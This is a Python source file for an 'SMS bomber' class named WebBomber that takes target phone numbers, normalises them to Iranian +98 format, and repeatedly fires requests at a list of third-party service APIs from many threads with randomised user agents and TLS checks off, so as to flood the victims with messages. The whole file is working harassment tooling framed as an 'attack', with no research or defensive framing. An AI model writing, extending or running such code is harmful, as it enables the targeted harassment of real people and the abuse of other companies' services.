import threading
import time
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed
from fake_useragent import UserAgent
from Core.api import API_LIST
import json

ua = UserAgent()
stop_events = {}

class WebBomber:
    def __init__(self):
        pass

    def start_attack(self, targets, threads, rounds, delay, attack_id, active_attacks):
        stop_events[attack_id] = threading.Event()
        norm_targets = []
        for t in targets:
            t = t.strip()
            if t.startswith('0'):
                t = '+98' + t[1:]
            elif t.startswith('98'):
                t = '+' + t
            elif not t.startswith('+'):
                t = '+98' + t
            norm_targets.append(t)

        all_api_lists = []
        for phone in norm_targets:
            api_list = API_LIST(phone)
            unique = []
            seen = set()
            for api in api_list:
                key = (api['url'], api.get('method', 'POST'))
                if key not in seen:
                    unique.append(api)
                    seen.add(key)
            all_api_lists.append(unique)

        combined = self._get_combined_list(all_api_lists)
        total_apis = len(combined)
        active_attacks[attack_id]['progress']['total'] = total_apis

        for r in range(rounds):
            if stop_events[attack_id].is_set():
                break
            success_count = 0
            failed_count = 0
            with ThreadPoolExecutor(max_workers=threads) as executor:
                future_to_api = {
                    executor.submit(self._send_request, api): api.get('name', 'Unknown')
                    for api in combined
                }
                for future in as_completed(future_to_api):
                    if stop_events[attack_id].is_set():
                        executor.shutdown(wait=False)
                        break
                    try:
                        ok = future.result()
                        if ok:
                            success_count += 1
                        else:
                            failed_count += 1
                    except:
                        failed_count += 1
                    active_attacks[attack_id]['progress'] = {
                        'round': r + 1,
                        'success': success_count,
                        'failed': failed_count,
                        'total': total_apis
                    }
                    time.sleep(delay)
            if not stop_events[attack_id].is_set() and r + 1 < rounds:
                time.sleep(3)

        active_attacks[attack_id]['status'] = 'completed'
        if attack_id in stop_events:
            del stop_events[attack_id]

    def _send_request(self, api_config):
        try:
            method = api_config.get('method', 'POST').upper()
            url = api_config['url']
            headers = api_config.get('headers', {}).copy()
            headers['User-Agent'] = ua.random
            kwargs = {'headers': headers, 'timeout': 5, 'verify': False}
            if 'payload' in api_config:
                kwargs['json'] = api_config['payload']
            elif 'data' in api_config:
                kwargs['data'] = api_config['data']
            elif 'params' in api_config:
                kwargs['params'] = api_config['params']
            resp = requests.request(method, url, **kwargs)
            return 200 <= resp.status_code < 300
        except:
            return False

    def _get_combined_list(self, api_lists):
        combined = []
        min_len = min(len(lst) for lst in api_lists)
        for i in range(min_len):
            for lst in api_lists:
                combined.append(lst[i])
        return combined

    def stop_attack(self, attack_id):
        if attack_id in stop_events:
            stop_events[attack_id].set()